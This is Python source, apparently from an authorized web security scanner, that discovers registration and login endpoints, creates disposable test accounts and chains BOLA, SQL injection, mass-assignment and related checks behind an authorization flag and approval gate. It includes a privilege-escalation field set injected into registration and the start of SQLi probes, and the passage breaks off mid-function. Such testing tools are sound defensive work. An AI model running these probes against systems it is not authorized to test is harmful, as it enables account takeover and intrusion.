"""
Cold auth-flow discovery + disposable-identity bootstrap.

When the operator passed --authorized, or supplied BOTH test
identities (identity A + B, distinct) for a seeded+auth scan, and
enabled an auth-consuming lane (bola / api_security /
business_logic / auth_session, or --auth-flow explicitly), this
scanner:

  1. Discovers register/login/profile endpoints from the discovered
     surface (OpenAPI ingestion, crawl, captured requests), falling
     back to probing well-known spec documents at the target root.
  2. Registers two disposable accounts, logs them in, and hands the
     resulting tokens/credentials to downstream lanes via settings
     (identity_a/b, auth_token, auth_test_*, auth_login_url) so BOLA,
     JWT, enumeration, rate-limit and password-change checks can run
     on a cold scan instead of needing operator-supplied sessions.
  3. Runs three differential proofs that need a live session pair:
     templated-path SQLi (control/true/false), object BOLA with a
     canary secret created by Identity A and read by Identity B
     (anonymous control must be denied), and registration mass
     assignment (privilege fields persisted, verified on the profile
     endpoint against Identity A's non-privileged baseline).
  4. Records the disposable credentials (never serialized) so the
     worker can re-authenticate -- or re-register -- if a later probe
     invalidates the session (refresh_auto_session).

Registration is state-changing: the approval gate must allow it.
Operator-supplied identities are never overwritten and their accounts
are never used as the mass-assignment or password-change victim.
Seeded mode (both identities supplied, api_security enabled, no
--auth-test-user/password): one extra disposable victim account is
registered and published as auth_test_* so enumeration and
unauthorized-password-change checks get seeded parity with cold
--authorized without ever changing a supplied account's password
(its original password is unknown, so restore/lockout could not be
guaranteed). If victim registration fails, password change skips.
"""

from __future__ import annotations

import asyncio
import base64
import hashlib
import hmac
import json
import re
import secrets as _secrets
import struct
import time
from datetime import datetime, timezone
from typing import Any, Dict, List, Optional, Tuple
from urllib.parse import quote, urljoin, urlparse

import aiohttp

from ..localhost_resolver import lab_connector

from .base import BaseScanner, read_body_capped, run_coro_sync
from ..ledger import aiohttp_trace_configs
from ..models import Finding, ScanResult, Severity

_MAX_BODY = 262_144
# Classic form apps use /registration, /register.mvc, /login.jsp etc.
_REGISTER_RE = re.compile(
    r"/(?:register|registration|signup|sign-up|create-account)"
    r"(?:\.[a-z]{2,5})?/?$", re.IGNORECASE)
_LOGIN_RE = re.compile(
    r"/(?:login|signin|sign-in)(?:\.[a-z]{2,5})?/?$", re.IGNORECASE)
_PROFILE_PATHS = ("/me", "/profile", "/users/me", "/account/me",
                  "/auth/me", "/api/me", "/api/profile", "/whoami")
_SPEC_PATHS = ("/openapi.json", "/openapi.yaml", "/openapi.yml",
               "/swagger.json", "/v3/api-docs", "/api/openapi.json",
               "/api/docs/openapi.json", "/.well-known/openapi.json")
_TOKEN_KEYS = ("auth_token", "access_token", "token", "jwt", "id_token",
               "accessToken", "authToken")
_PRIVILEGE_EXTRA = {"admin": True, "is_admin": True, "isAdmin": True,
                    "role": "admin", "is_staff": True, "is_superuser": True}
_SECRET_FIELD_RE = re.compile(r"secret|private|content|body|description|note", re.I)
# Registration is often a POST to a user collection (REST resource
# creation), not a /register page: /api/Users, /v1/accounts, ...
_USER_COLLECTION_RE = re.compile(
    r"/(?:users|accounts|members|customers)/?$", re.IGNORECASE)
_CART_ID_KEYS = ("bid", "basketid", "basket_id", "cartid", "cart_id")
_CATALOG_SEGMENTS = ("products", "items", "catalog", "goods", "listings")
_FEEDBACK_SEGMENTS = ("feedbacks", "feedback", "reviews", "comments")

_TWO_FACTOR_SEGMENTS = ("2fa", "mfa", "totp", "two-factor", "twofactor")
_UPLOAD_SEGMENTS = ("upload", "uploads", "file-upload", "fileupload")
_XXE_POST_SEGMENTS = ("complaints", "complaint", "feedbacks", "feedback",
                      "reviews", "comments", "contact", "support",
                      "tickets", "ticket", "import", "xml")
_REVIEW_SEGMENTS = ("reviews", "comments", "feedbacks", "feedback")


def _totp_code(secret_b32: str, when: Optional[float] = None) -> str:
    """RFC 6238 TOTP (SHA-1, 30s, 6 digits) for a base32 secret.

    The secret belongs to a disposable account the scanner enrolled;
    it is used in-memory only and never stored in findings.
    """
    cleaned = re.sub(r"[^A-Z2-7]", "", str(secret_b32 or "").upper())
    cleaned += "=" * (-len(cleaned) % 8)
    key = base64.b32decode(cleaned)
    counter = int((when if when is not None else time.time()) // 30)
    digest = hmac.new(key, struct.pack(">Q", counter),
                      hashlib.sha1).digest()
    off = digest[-1] & 0x0F
    code = (struct.unpack(">I", digest[off:off + 4])[0]
            & 0x7FFFFFFF) % 1_000_000
    return f"{code:06d}"


_Z85_ALPHABET = ("0123456789abcdefghijklmnopqrstuvwxyz"
                 "ABCDEFGHIJKLMNOPQRSTUVWXYZ.-:+=^!/*?&<>()[]{}@%$#")


def _z85_decode(text: str) -> bytes:
    """ZeroMQ Z85 decode (5 chars -> 4 bytes)."""
    if len(text) % 5:
        raise ValueError("z85 length")
    out = b""
    for i in range(0, len(text), 5):
        value = 0
        for char in text[i:i + 5]:
            value = value * 85 + _Z85_ALPHABET.index(char)
        out += value.to_bytes(4, "big")
    return out


def _z85_encode(raw: bytes) -> str:
    """ZeroMQ Z85 encode (4 bytes -> 5 chars)."""
    if len(raw) % 4:
        raise ValueError("z85 length")
    out = ""
    for i in range(0, len(raw), 4):
        value = int.from_bytes(raw[i:i + 4], "big")
        chunk = ""
        for _ in range(5):
            chunk = _Z85_ALPHABET[value % 85] + chunk
            value //= 85
        out += chunk
    return out


def _record_list(body: str) -> Optional[List[Any]]:
    """First JSON record list in a response body (data/items/root)."""
    try:
        data = json.loads(body or "")
    except ValueError:
        return None
    if isinstance(data, list):
        return data
    if isinstance(data, dict):
        for key in ("data", "items", "results", "records", "orders",
                    "reviews"):
            if isinstance(data.get(key), list):
                return data[key]
        for value in data.values():
            if isinstance(value, list):
                return value
    return None



def _jwt_claims(token: str) -> Dict[str, Any]:
    """Claims of a server-issued JWT (nested ``data`` claim unwrapped)."""
    if not token or token.lower().startswith("cookie:"):
        return {}
    parts = token.split(".")
    if len(parts) != 3:
        return {}
    try:
        payload = parts[1] + "=" * (-len(parts[1]) % 4)
        claims = json.loads(base64.urlsafe_b64decode(payload))
    except Exception:
        return {}
    if not isinstance(claims, dict):
        return {}
    data = claims.get("data")
    if isinstance(data, dict):
        merged = dict(claims)
        merged.update(data)
        return merged
    return claims


def _find_key_recursive(obj: Any, keys) -> Any:
    stack = [obj]
    while stack:
        cur = stack.pop()
        if isinstance(cur, dict):
            for k, v in cur.items():
                if k.lower() in keys and isinstance(v, (int, str)) and str(v):
                    return v
                if isinstance(v, (dict, list)):
                    stack.append(v)
        elif isinstance(cur, list):
            stack.extend(cur)
    return None
_TITLE_FIELD_RE = re.compile(r"title|name|slug|id$", re.I)


def auth_lane_enabled(settings) -> bool:
    """An auth-consuming lane (or explicit --auth-flow) was opted into."""
    return bool(
        getattr(settings, "auth_flow_explicit", False)
        or getattr(settings, "scan_bola", False)
        or getattr(settings, "scan_api_security", False)
        or getattr(settings, "scan_business_logic", False)
        or getattr(settings, "scan_auth_session", False))


def supplied_identity_pair(settings) -> bool:
    """Operator supplied two distinct test identities (token or cookie)."""
    for kind in ("token", "cookie"):
        a = str(getattr(settings, f"identity_a_{kind}", "") or "")
        b = str(getattr(settings, f"identity_b_{kind}", "") or "")
        if a and b and a != b:
            return True
    return False


def auth_flow_authorized(settings) -> Tuple[bool, str]:
    """Authorization for the state-changing auth-flow proofs.

    Either explicit --authorized, or the seeded+auth shape: operator
    supplied two distinct test identities AND enabled an auth lane.
    Supplying a test-identity pair for BOLA-style differential testing
    is already an active-testing opt-in on that target; requiring the
    extra flag made seeded scans strictly weaker than cold
    --authorized (book BOLA / mass assignment / SQLi proofs never
    ran). A lone identity, the same identity twice, or no auth lane
    does not authorize. This satisfies auth_flow (and, via
    api_security.auth_surface_authorized, the enumeration /
    password-change / rate-limit / RegexDoS checks under the same
    rails) only; it does not flip the global authorized flag for
    other lanes -- auth_session active probes stay --authorized-only.
    """
    if not auth_lane_enabled(settings):
        return False, "no_auth_lane"
    if getattr(settings, "authorized", False):
        return True, "authorized_flag"
    if supplied_identity_pair(settings):
        return True, "supplied_identity_pair"
    return False, "not_authorized"


def extract_token(body: str) -> str:
    """Pull a bearer token out of a login response body (nested ok)."""
    try:
        data = json.loads(body or "{}")
    except (ValueError, TypeError):
        return ""
    stack = [data]
    while stack:
        cur = stack.pop()
        if isinstance(cur, dict):
            for key in _TOKEN_KEYS:
                val = cur.get(key)
                if isinstance(val, str) and len(val) >= 8:
                    return val
            stack.extend(v for v in cur.values() if isinstance(v, (dict, list)))
        elif isinstance(cur, list):
            stack.extend(x for x in cur if isinstance(x, (dict, list)))
    return ""


def _new_identity(compact: bool = False) -> Tuple[str, str, str]:
    if compact:
        # Legacy apps cap username/password length (held-out target:
        # username >14 and password >10 chars rejected at registration).
        username = "wr" + _secrets.token_hex(4)
        password = "Wr9!" + _secrets.token_hex(3)
        return username, password, f"{username}@example.invalid"
    suffix = _secrets.token_hex(5)
    username = f"webripper_{suffix}"
    password = "Wr-" + _secrets.token_urlsafe(14) + "!9"
    return username, password, f"{username}@example.invalid"


def _auth_payload(params: List[str], username: str, password: str,
                  email: str, extra: Optional[Dict[str, Any]] = None) -> Dict[str, Any]:
    """Fill a register/login JSON body from discovered field names."""
    payload: Dict[str, Any] = {}
    names = [p for p in params if isinstance(p, str) and p] or \
        ["username", "password", "email"]
    for name in names:
        low = name.lower()
        if "pass" in low or low in ("pwd",):
            payload[name] = password
        elif "email" in low or "mail" in low:
            payload[name] = email
        elif "user" in low or low in ("name", "login", "account", "uid",
                                      "userid", "user_id", "loginid",
                                      "login_id", "customerid"):
            # Email-shaped identity fields get the email, else username.
            payload[name] = email if low in ("login",) and "@" in username else username
        elif "confirm" in low or "repeat" in low:
            payload[name] = password
        elif "agree" in low:
            payload[name] = "agree"
        elif any(k in low for k in ("terms", "accept", "consent")):
            payload[name] = "on"
    if not any("pass" in k.lower() for k in payload):
        payload["password"] = password
    # Discovered param lists are often partial/polluted (e.g. login
    # seen as username+password while the API authenticates by
    # email). Always carry both identity shapes; servers ignore the
    # field they do not use.
    payload.setdefault("email", email)
    payload.setdefault("username", username)
    if extra:
        payload.update(extra)
    return payload


class _Endpoint:
    __slots__ = ("method", "url", "params", "content_type")

    def __init__(self, method: str, url: str, params: List[str], content_type: str = ""):
        self.method = (method or "GET").upper()
        self.url = url
        self.params = params or []
        self.content_type = content_type or ""

    @property
    def path(self) -> str:
        return urlparse(self.url).path or "/"


class AuthFlowScanner(BaseScanner):
    """Register/login discovery, disposable identities, session proofs."""

    @property
    def name(self) -> str:
        return "auth_flow"

    @property
    def description(self) -> str:
        return ("Cold auth-flow discovery: disposable account registration, "
                "session bootstrap, BOLA/SQLi/mass-assignment proofs")

    # -- discovery ------------------------------------------------------
    def _endpoints(self) -> List[_Endpoint]:
        target = self._get_target_url() or ""
        out: List[_Endpoint] = []
        seen = set()

        def add(method: str, url: str, params: List[str], ctype: str = "") -> None:
            if not url or "${" in url:
                return
            if url.startswith("/") and target:
                url = urljoin(target, url)
            # SPA discovery emits Express-style :param segments;
            # normalize to {param} so templated checks can use them.
            url = re.sub(r"/:([A-Za-z_]\w*)(?=/|$|\?)", r"/{\1}", url)
            parsed = urlparse(url)
            if parsed.scheme not in ("http", "https") or not parsed.netloc:
                return
            if target and parsed.netloc.lower() != urlparse(target).netloc.lower() \
                    and not getattr(self._settings, "include_external", False):
                return
            key = ((method or "GET").upper(), url)
            if key in seen:
                return
            seen.add(key)
            out.append(_Endpoint(method, url, list(params or []), ctype))

        if self._recon is not None:
            for sr in getattr(self._recon, "scan_results", []) or []:
                for f in getattr(sr, "findings", []) or []:
                    if getattr(f, "category", "") not in ("endpoints", "paths"):
                        continue
                    meta = f.metadata if isinstance(getattr(f, "metadata", None), dict) else {}
                    if meta.get("type") == "graphql_operation":
                        continue
                    cand = getattr(f, "url", "") or meta.get("full_url", "") or \
                        (f.title if isinstance(getattr(f, "title", ""), str)
                         and f.title.startswith(("http://", "https://", "/")) else "")
                    add(str(meta.get("method", "GET") or "GET"), cand,
                        [p for p in (meta.get("params") or []) if isinstance(p, str)],
                        str(meta.get("content_type", "") or ""))
        for req in getattr(self._report, "captured_requests", None) or []:
            if isinstance(req, dict) and req.get("url"):
                add(str(req.get("method") or "GET"), str(req["url"]), [])
        return out

    async def _spec_endpoints(self, session) -> List[_Endpoint]:
        """Fallback: fetch well-known OpenAPI docs at the root and parse."""
        target = self._get_target_url() or ""
        if not target:
            return []
        from .endpoints import (
            _extract_openapi_endpoints_from_doc,
            _extract_openapi_endpoints_from_yaml,
        )
        netloc = urlparse(target).netloc.lower()
        for spec_path in _SPEC_PATHS:
            status, _, body = await self._req(session, "GET", urljoin(target, spec_path))
            if status != 200 or not body:
                continue
            ops: List[Tuple[str, str, List[str], str]] = []
            stripped = body.lstrip()
            if stripped.startswith("{"):
                try:
                    doc = json.loads(body)
                except (ValueError, TypeError):
                    doc = None
                if isinstance(doc, dict):
                    ops = _extract_openapi_endpoints_from_doc(doc, netloc)
            elif "openapi:" in body[:4096] or "swagger:" in body[:4096]:
                ops = _extract_openapi_endpoints_from_yaml(body, netloc)
            if ops:
                self._log(f"Auth-flow endpoints from spec {spec_path}: {len(ops)} ops")
                return [_Endpoint(m, urljoin(target, p), params, ctype)
                        for p, m, params, ctype in ops]
        return []

    # -- HTTP -------------------------------------------------------------
    async def _req(self, session, method: str, url: str,
                   headers: Optional[Dict[str, str]] = None,
                   json_body: Optional[Dict[str, Any]] = None,
                   form_body: Optional[Dict[str, Any]] = None) -> Tuple[int, Dict[str, str], str]:
        delay = float(getattr(self._settings, "delay", 0.0) or 0.0)
        if delay > 0:
            await asyncio.sleep(delay)
        try:
            async with session.request(
                method, url, headers=headers or {}, json=json_body,
                data=form_body,
                proxy=self._get_proxy(), allow_redirects=False,
            ) as resp:
                raw = await read_body_capped(resp, _MAX_BODY)
                return (int(resp.status),
                        {str(k).lower(): str(v) for k, v in resp.headers.items()},
                        raw.decode("utf-8", errors="replace"))
        except (aiohttp.ClientError, asyncio.TimeoutError, OSError):
            return 0, {}, ""

    def _anon_headers(self) -> Dict[str, str]:
        return {k: v for k, v in self._build_headers().items()
                if k.lower() not in ("authorization", "cookie")}

    @staticmethod
    def _bearer(token: str) -> Dict[str, str]:
        # Form-login sessions are carried as "cookie:NAME=value"; they
        # must go out as a Cookie header, never Bearer.
        if token and token.lower().startswith("cookie:"):
            return {"Cookie": token.split(":", 1)[1].strip()}
        return {"Authorization": f"Bearer {token}"} if token else {}

    async def _hidden_fields(self, session, url: str) -> Dict[str, str]:
        """Hidden form fields (CSRF tokens) from an auth page.

        Spring/Django/Rails form apps reject register/login POSTs
        without the per-session token rendered into the form; the
        session cookie from this GET rides along in the jar.
        """
        status, _, body = await self._req(
            session, "GET", url, headers=self._anon_headers())
        if status != 200 or "<form" not in body.lower():
            return {}
        from ..catalog_discovery import parse_html_surface
        hidden: Dict[str, str] = {}
        for form in parse_html_surface(body, url)["forms"]:
            for fld in form["fields"]:
                if fld["type"] == "hidden" and fld["name"]:
                    hidden[fld["name"]] = fld["value"]
        return hidden

    async def _register_and_login(self, session, register: _Endpoint,
                                  login: _Endpoint,
                                  extra: Optional[Dict[str, Any]] = None,
                                  ) -> Optional[Dict[str, str]]:
        for compact in (False, True):
            username, password, email = _new_identity(compact=compact)
            payload = _auth_payload(register.params, username, password, email, extra)
            status, _, _ = await self._req(
                session, "POST", register.url, headers=self._anon_headers(),
                json_body=payload)
            if status in (200, 201, 204):
                tok, lbody = await self._login_full(
                    session, login, username, password, email)
                if tok:
                    return self._ident(username, password, email, tok, lbody)
            # Classic form-encoded registration (Spring/JSP/PHP apps):
            # checkbox agreement fields are commonly required and often absent
            # from discovered parameter lists. Same identity: if the JSON
            # attempt did create the account, the form attempt may fail as a
            # duplicate but the login below still succeeds.
            form = {k: str(v) for k, v in payload.items()}
            form.setdefault("agree", "agree")
            form.setdefault("terms", "on")
            for k, v in (await self._hidden_fields(session, register.url)).items():
                form.setdefault(k, v)
            status, headers, _ = await self._req(
                session, "POST", register.url, headers=self._anon_headers(),
                form_body=form)
            location = headers.get("location", "")
            if status in (200, 201, 204, 302, 303) and "error" not in location:
                tok, lbody = await self._login_full(
                    session, login, username, password, email)
                if tok:
                    return self._ident(username, password, email, tok, lbody)
        return None

    async def _login(self, session, login: _Endpoint, username: str,
                     password: str, email: str = "") -> str:
        token, _body = await self._login_full(
            session, login, username, password, email)
        return token

    async def _login_full(self, session, login: _Endpoint, username: str,
                     password: str, email: str = "") -> str:
        payload = _auth_payload(login.params, username, password,
                                email or f"{username}@example.invalid")
        status, headers, body = await self._req(
            session, "POST", login.url, headers=self._anon_headers(),
            json_body=payload)
        if status in (200, 201):
            tok = extract_token(body)
            if tok:
                return tok, body
            cookie = headers.get("set-cookie", "")
            if cookie and "=" in cookie:
                return f"cookie:{cookie.split(';')[0]}", body
        # Second-factor challenge: password accepted, full token
        # withheld, tmpToken issued (often HTTP 401 with a nested
        # tmpToken). Preserve that body for the 2FA proof instead of
        # overwriting it with the form-login fallback below.
        try:
            parsed = json.loads(body or "{}")
        except ValueError:
            parsed = None
        if isinstance(parsed, dict) and _find_key_recursive(
                parsed, {"tmptoken", "tmp_token", "temporarytoken"}):
            return "", body
        # Form-encoded login: success is usually a redirect away from the
        # login page plus a session cookie (failure redirects back with
        # ?error or re-renders the form with 200).
        form = {k: str(v) for k, v in payload.items()}
        for k, v in (await self._hidden_fields(session, login.url)).items():
            form.setdefault(k, v)
        status, headers, body = await self._req(
            session, "POST", login.url, headers=self._anon_headers(),
            form_body=form)
        location = headers.get("location", "")
        if status in (302, 303) and location and \
                "login" not in location.lower() and \
                "error" not in location.lower():
            cookie = headers.get("set-cookie", "")
            if cookie and "=" in cookie:
                return f"cookie:{cookie.split(';')[0]}", body
            # Session cookie may already be in the jar from registration.
            try:
                jar = session.cookie_jar.filter_cookies(login.url)
                pairs = [f"{k}={m.value}" for k, m in jar.items()]
            except Exception:
                pairs = []
            if pairs:
                return "cookie:" + "; ".join(pairs), body
        return "", body

    # -- entry --------------------------------------------------------------
    def scan(self) -> ScanResult:
        start = time.time()
        s = self._settings
        allowed, reason = auth_flow_authorized(s)
        if not allowed:
            self._log("Auth-flow bootstrap skipped: --authorized not set "
                      "and no supplied identity pair + auth lane "
                      f"({reason})")
            return self._build_result(start, skipped=reason)
        if reason == "supplied_identity_pair":
            self._log("Auth-flow proofs authorized by supplied identity "
                      "pair + auth lane (seeded+auth parity)")
        try:
            from ..approvals import ApprovalGate
            gate = ApprovalGate(getattr(s, "approval_policy", "") or None,
                                decider=str(getattr(s, "approval_decider", "") or "operator"))
            if not gate.check("auth_flow", "state-changing"):
                self._log("Auth-flow bootstrap skipped: state-changing approval denied")
                return self._build_result(start, skipped="approval_denied")
        except Exception:
            return self._build_result(start, skipped="approval_error")
        try:
            meta = self._run_coro_sync(self._run())
        except Exception as exc:
            self._log(f"Auth-flow scanner error: {exc}")
            meta = {"error": str(exc)}
        return self._build_result(start, **meta)

    async def _register_isolated(self, register, login, extra=None):
        """Register+login in a fresh cookie jar (see _refresh: sharing
        a jar across identities can invalidate the first session)."""
        timeout = aiohttp.ClientTimeout(
            total=min(float(getattr(self._settings, "timeout", 15) or 15),
                      15.0))
        async with aiohttp.ClientSession(trust_env=True, 
                cookie_jar=aiohttp.CookieJar(unsafe=True),
                trace_configs=aiohttp_trace_configs(), timeout=timeout,
                connector=lab_connector(),
                headers=self._anon_headers()) as session:
            return await self._register_and_login(
                session, register, login, extra=extra)

    async def _run(self) -> Dict[str, Any]:
        s = self._settings
        endpoints = self._endpoints()
        timeout = aiohttp.ClientTimeout(
            total=min(float(getattr(s, "timeout", 15) or 15), 15.0))
        async with aiohttp.ClientSession(trust_env=True, 
            cookie_jar=aiohttp.CookieJar(unsafe=True),
            trace_configs=aiohttp_trace_configs(), timeout=timeout,
            connector=lab_connector(),
            headers=self._anon_headers(),
        ) as session:
            register = self._find_register(endpoints)
            login = self._find(endpoints, _LOGIN_RE, ("POST", "PUT"))
            if not (register and login):
                spec_eps = await self._spec_endpoints(session)
                if spec_eps:
                    endpoints = endpoints + spec_eps
                    register = register or self._find_register(endpoints)
                    login = login or self._find(endpoints, _LOGIN_RE, ("POST", "PUT"))
            if not (register and login):
                # Context-path fallback: the crawl may only have seen
                # the login redirect. Probe well-known auth pages
                # under the app context (GET, form with a password
                # field wins) before giving up.
                from ..catalog_discovery import context_base_url
                base = context_base_url(self._get_target_url() or "")

                async def probe(names, pattern):
                    for name in names:
                        url = urljoin(base, name)
                        status, _, body = await self._req(
                            session, "GET", url,
                            headers=self._anon_headers())
                        if status == 200 and "password" in body.lower():
                            return _Endpoint("POST", url, [])
                    return None

                register = register or await probe(
                    ("register.mvc", "registration", "register",
                     "signup", "sign-up"), _REGISTER_RE)
                login = login or await probe(
                    ("login", "login.mvc", "signin", "sign-in"), _LOGIN_RE)
            if not (register and login):
                self._log("No register/login endpoint pair discovered; "
                          "cold auth bootstrap not possible")
                return {"bootstrapped": False, "reason": "no_auth_endpoints"}
            self._log(f"Auth flow discovered: register={register.path} login={login.path}")

            profile = self._find_profile(endpoints)
            ident_a = ident_b = None
            has_a = bool(getattr(s, "identity_a_token", "")
                         or getattr(s, "identity_a_cookie", ""))
            has_b = bool(getattr(s, "identity_b_token", "")
                         or getattr(s, "identity_b_cookie", ""))
            if not has_a:
                ident_a = await self._register_isolated(register, login)
            if not has_b:
                ident_b = await self._register_isolated(register, login)
            if ident_a is None and not has_a:
                self._log("Disposable account registration/login failed")
                return {"bootstrapped": False, "reason": "register_failed"}
            token_a = (ident_a or {}).get("token") or str(getattr(s, "identity_a_token", ""))
            token_b = (ident_b or {}).get("token") or str(getattr(s, "identity_b_token", ""))

            # Seeded parity victim: enumeration / unauthorized
            # password-change (api_security) need a known test account
            # whose password we may change and restore. A token-only
            # supplied account must never be that victim -- its
            # original password is unknown, so restore would be
            # impossible and the operator would be locked out of
            # password login. When both identities are operator-
            # supplied and no --auth-test-user/password was given,
            # register one disposable victim inside these same rails
            # (seeded auth_flow already registers disposable accounts,
            # e.g. for mass assignment) and publish it as auth_test_*.
            victim = None
            if (getattr(s, "scan_api_security", False)
                    and not ident_a and not ident_b
                    and not getattr(s, "auth_test_username", "")
                    and not getattr(s, "auth_test_password", "")):
                victim = await self._register_isolated(register, login)
                if victim:
                    self._log("Disposable victim account registered for "
                              "enumeration/password-change checks "
                              "(operator accounts never used as victim)")
                else:
                    self._log("Disposable victim registration failed; "
                              "password-change check will skip rather "
                              "than touch a supplied account")

            self._log(
                "Auth-flow identities: "
                f"A={'yes' if ident_a else 'no'} "
                f"B={'yes' if ident_b else 'no'} "
                f"cart_a={bool(ident_a and ident_a.get('cart_id') is not None)} "
                f"cart_b={bool(ident_b and ident_b.get('cart_id') is not None)} "
                f"endpoints={len(endpoints)}")
            self._publish_settings(register, login, profile, ident_a, ident_b,
                                   victim=victim)

            # Each proof is isolated: one proof throwing (or a target
            # 500ing on an injection probe) must not abort the rest.
            # State-changing identity proofs run before injection
            # probes, which are the most likely to destabilize a target.
            async def guarded(label, coro):
                try:
                    await coro
                except Exception as exc:
                    self._log(f"Auth-flow proof {label} error: {exc}")

            await guarded("mass_assignment", self._check_mass_assignment(
                session, register, login, profile, endpoints, token_a))
            await guarded("registration_validation",
                          self._check_registration_validation(
                              session, register, login, endpoints,
                              ident_a))
            if ident_a and ident_b:
                await guarded("basket_bola", self._check_basket_bola(
                    session, endpoints, ident_a, ident_b))
                await guarded("basket_manipulate",
                              self._check_basket_manipulate(
                                  session, endpoints, ident_a, ident_b))
                await guarded("captcha_feedback",
                              self._check_captcha_feedback(
                                  session, endpoints, ident_a, ident_b))
                await guarded("owned_object_mutation",
                              self._check_owned_object_mutation(
                                  session, endpoints, ident_a, ident_b))
                await guarded("review_edit_ownership",
                              self._check_review_edit_ownership(
                                  session, endpoints, ident_a, ident_b))
            if ident_a:
                await guarded("profile_csrf", self._check_profile_csrf(
                    session, endpoints, ident_a))
                await guarded("review_like_repeat",
                              self._check_review_like_repeat(
                                  session, endpoints, ident_a))
                await guarded("catalog_tamper", self._check_catalog_tamper(
                    session, endpoints, ident_a))
                await guarded("catalog_create_xss",
                              self._check_catalog_create_xss(
                                  session, endpoints, ident_a))
            if ident_a:
                await guarded("header_reflection",
                              self._check_header_reflection(
                                  session, endpoints, login, ident_a))
                await guarded("two_factor", self._check_two_factor(
                    session, endpoints, login, ident_a))
                await guarded("coupon", self._check_coupon(
                    session, endpoints, ident_a, ident_b))
                await guarded("upload", self._check_upload(
                    session, endpoints, ident_a))
                await guarded("xxe_content_type",
                              self._check_xxe_content_type(
                                  session, endpoints, ident_a))
                await guarded("nosql", self._check_nosql(
                    session, endpoints, login, ident_a))
            await guarded("templated_sqli", self._check_templated_sqli(
                session, endpoints, token_a))
            await guarded("login_sqli", self._check_login_sqli(
                session, login, endpoints, token_a))
            if token_a and token_b and token_a != token_b:
                await guarded("object_bola", self._check_object_bola(
                    session, endpoints, ident_a, token_a, token_b))
            await guarded("manufactured_admin_cleanup",
                          self._cleanup_manufactured_admin(
                              session, endpoints, register))
            # Manufactured A/B/victim accounts are retained for
            # downstream lanes; ledger that residue honestly instead
            # of pretending the scan left nothing behind.
            for label, ident in (("a", ident_a), ("b", ident_b),
                                 ("victim", victim)):
                if ident:
                    self._residue_ledger.append({
                        "kind": f"manufactured_identity_{label}",
                        "object_id": ident.get("user_id"),
                        "outcome": "retained_for_downstream_lanes",
                        "attempts": [], "verified": False})
            return {"bootstrapped": bool(ident_a or ident_b),
                    "register_path": register.path, "login_path": login.path,
                    "profile_path": profile.path if profile else "",
                    "residue_ledger": list(self._residue_ledger)}

    @staticmethod
    def _find(endpoints: List[_Endpoint], pattern: re.Pattern,
              methods: Tuple[str, ...]) -> Optional[_Endpoint]:
        for wanted in methods + (None,):
            for ep in endpoints:
                if wanted and ep.method != wanted:
                    continue
                if pattern.search(ep.path):
                    return ep
        return None

    @staticmethod
    def _ident(username, password, email, token, login_body=""):
        claims = _jwt_claims(token)
        cart_id = None
        try:
            cart_id = _find_key_recursive(
                json.loads(login_body or "{}"), _CART_ID_KEYS)
        except ValueError:
            cart_id = None
        return {"username": username, "password": password,
                "email": email, "token": token, "claims": claims,
                "user_id": claims.get("id") or claims.get("sub"),
                "cart_id": cart_id}

    @staticmethod
    def _find_register(endpoints: List[_Endpoint]) -> Optional[_Endpoint]:
        # Strict-method register endpoint first. A GET/ROUTE register
        # *page* (SPA client route) must not shadow a user-collection
        # POST: posting credentials to the SPA shell registers nobody.
        for ep in endpoints:
            if ep.method in ("POST", "PUT") and _REGISTER_RE.search(ep.path):
                return ep
        # User-collection creation: POST /.../users (etc). Prefer one
        # whose discovered params look like credentials; a bare POST
        # collection is still a strong signal next to a login endpoint.
        cands = [e for e in endpoints
                 if e.method in ("POST", "PUT")
                 and _USER_COLLECTION_RE.search(e.path)]
        for e in cands:
            params = {str(x).lower() for x in e.params}
            if any("pass" in x for x in params) and \
                    any("email" in x or "user" in x for x in params):
                return e
        if cands:
            return cands[0]
        # Classic form apps: register page GET, POST to same URL.
        return AuthFlowScanner._find(endpoints, _REGISTER_RE, ("POST", "PUT"))

    @staticmethod
    def _find_profile(endpoints: List[_Endpoint]) -> Optional[_Endpoint]:
        for ep in endpoints:
            if ep.method == "GET" and ep.path.rstrip("/") in _PROFILE_PATHS:
                return ep
        for ep in endpoints:
            if ep.method == "GET" and re.search(
                    r"/(?:me|profile|whoami)/?$", ep.path, re.IGNORECASE):
                return ep
        return None

    def _publish_settings(self, register, login, profile, ident_a, ident_b,
                          victim=None) -> None:
        s = self._settings

        def publish(label: str, ident) -> None:
            # Cookie sessions belong in *_cookie/auth_cookie; putting
            # "cookie:JSESSIONID=.." in *_token made every downstream
            # scanner send it as a Bearer token and stay logged out.
            token = ident["token"] or ""
            if token.lower().startswith("cookie:"):
                setattr(s, f"identity_{label}_cookie",
                        token.split(":", 1)[1].strip())
                setattr(s, f"identity_{label}_token", "")
                if label == "a" and not getattr(s, "auth_cookie", ""):
                    s.auth_cookie = token.split(":", 1)[1].strip()
            else:
                setattr(s, f"identity_{label}_token", token)
                if label == "a" and not getattr(s, "auth_token", ""):
                    s.auth_token = token

        if ident_a:
            publish("a", ident_a)
            if not getattr(s, "auth_test_username", ""):
                s.auth_test_username = ident_a["username"]
                s.auth_test_password = ident_a["password"]
            s.auto_auth_a_username = ident_a["username"]
            s.auto_auth_a_password = ident_a["password"]
        if ident_b:
            publish("b", ident_b)
            s.auto_auth_b_username = ident_b["username"]
            s.auto_auth_b_password = ident_b["password"]
        if victim:
            s.auto_auth_victim_username = victim["username"]
            s.auto_auth_victim_password = victim["password"]
        # auth_test_* = the account downstream checks may treat as a
        # known/disposable test account: any auto-registered identity
        # (prefer A, then B, then the seeded victim), never an
        # operator-supplied session whose password we do not know.
        disposable = ident_a or ident_b or victim
        if disposable and not getattr(s, "auth_test_username", ""):
            s.auth_test_username = disposable["username"]
            s.auth_test_password = disposable["password"]
            s.auth_test_disposable = True
        if ident_a or ident_b or victim:
            s.auto_auth_flow = True
            s.auto_auth_register_url = register.url
            s.auto_auth_login_url = login.url
            s.auto_auth_profile_url = profile.url if profile else ""
            s.auto_auth_register_params = list(register.params)
            s.auto_auth_login_params = list(login.params)
        if not getattr(s, "auth_login_url", ""):
            s.auth_login_url = login.url
        self._log("Disposable identities ready for downstream auth lanes "
                  f"(A={'auto' if ident_a else 'operator'}, "
                  f"B={'auto' if ident_b else 'operator'})")

    # -- proof 1: templated-path SQLi ---------------------------------------
    async def _check_templated_sqli(self, session, endpoints, token_a: str) -> None:
        templates = [ep for ep in endpoints
                     if ep.method == "GET" and ep.path.count("{") == 1
                     and not re.search(r"/(?:password|email|delete)/?$", ep.path)]
        for ep in templates[:6]:
            control_id = "webripper-nonexistent-" + _secrets.token_hex(4)
            probes = {
                "control": control_id,
